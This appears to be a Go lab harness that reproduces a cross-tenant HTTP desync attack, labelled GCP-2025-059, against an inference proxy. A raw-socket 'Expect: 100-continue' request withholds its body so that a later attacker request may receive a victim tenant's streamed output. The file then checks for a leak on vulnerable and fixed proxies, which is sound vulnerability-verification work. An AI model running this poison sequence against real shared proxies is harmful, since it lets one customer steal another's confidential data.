package lab

import (
	"fmt"
	"io"
	"net"
	"strings"
	"time"
)

// ScenarioResult captures the observable outcome of the desync attack
// scenario against one proxy instance.
type ScenarioResult struct {
	// PoisonTranscript is everything the attacker received for the
	// poisoned Expect: 100-continue request.
	PoisonTranscript string
	// VictimResponse is the full raw response the victim client received
	// for its own streaming request.
	VictimResponse string
	// AttackerResponse is the full raw response the attacker received for
	// its follow-up normal streaming request.
	AttackerResponse string
	// Leak is true when the attacker's follow-up response contains the
	// victim tenant's marker, i.e. the victim's inference output was
	// delivered to the attacker.
	Leak bool
	// VictimGotOwnMarker is true when the victim actually received its own
	// marker (expected only against the fixed proxy).
	VictimGotOwnMarker bool
	// AttackerGotOwnMarker is true when the attacker's follow-up response
	// contains the attacker's own marker (expected only against the fixed
	// proxy).
	AttackerGotOwnMarker bool
}

// RunScenario executes the three-step attack from GCP-2025-059 against
// the proxy at proxyAddr:
//
//	(a) the attacker sends a request with "Expect: 100-continue", receives
//	    the 100, and then never sends the body;
//	(b) a victim tenant sends a normal streaming request;
//	(c) the attacker sends a normal streaming request and checks whether
//	    the response it gets is actually the victim's.
func RunScenario(proxyAddr string) (*ScenarioResult, error) {
	res := &ScenarioResult{}

	// (a) Poison request.
	poison, err := sendPoison(proxyAddr)
	if err != nil {
		return nil, fmt.Errorf("poison step: %w", err)
	}
	res.PoisonTranscript = poison

	// (b) Victim's normal streaming request.
	victim, err := sendNormal(proxyAddr, "VICTIM", "victim-confidential-prompt")
	if err != nil {
		return nil, fmt.Errorf("victim step: %w", err)
	}
	res.VictimResponse = victim

	// (c) Attacker's normal streaming request.
	attacker, err := sendNormal(proxyAddr, "ATTACKER", "attacker-prompt")
	if err != nil {
		return nil, fmt.Errorf("attacker step: %w", err)
	}
	res.AttackerResponse = attacker

	res.Leak = strings.Contains(attacker, MarkerFor("VICTIM"))
	res.VictimGotOwnMarker = strings.Contains(victim, MarkerFor("VICTIM"))
	res.AttackerGotOwnMarker = strings.Contains(attacker, MarkerFor("ATTACKER"))
	return res, nil
}

// sendPoison performs step (a) over a raw socket: it sends only the
// request headers with Expect: 100-continue and a declared Content-Length,
// waits for the 100 Continue, and then deliberately withholds the body,
// recording everything the proxy sends back until it gives up / closes.
func sendPoison(proxyAddr string) (string, error) {
	conn, err := net.Dial("tcp", proxyAddr)
	if err != nil {
		return "", err
	}
	defer closeQuietly(conn)

	body := `{"tenant":"ATTACKER","prompt":"poison"}`
	headers := fmt.Sprintf("POST /v1/stream HTTP/1.1\r\nHost: lab\r\nContent-Type: application/json\r\nContent-Length: %d\r\nExpect: 100-continue\r\n\r\n", len(body))
	if _, err := io.WriteString(conn, headers); err != nil {
		return "", err
	}
	// Never send the body. Read whatever comes back (100 Continue, then
	// eventually an error / close once the proxy's body wait expires).
	_ = conn.SetReadDeadline(time.Now().Add(5 * time.Second))
	out, _ := io.ReadAll(conn)
	return string(out), nil
}

// sendNormal performs a complete, well-behaved streaming request over a
// raw socket and returns the raw response bytes.
func sendNormal(proxyAddr, tenant, prompt string) (string, error) {
	conn, err := net.Dial("tcp", proxyAddr)
	if err != nil {
		return "", err
	}
	defer closeQuietly(conn)

	body := fmt.Sprintf(`{"tenant":%q,"prompt":%q}`, tenant, prompt)
	req := fmt.Sprintf("POST /v1/stream HTTP/1.1\r\nHost: lab\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(body), body)
	if _, err := io.WriteString(conn, req); err != nil {
		return "", err
	}
	_ = conn.SetReadDeadline(time.Now().Add(5 * time.Second))
	out, err := io.ReadAll(conn)
	if err != nil {
		return string(out), err
	}
	return string(out), nil
}
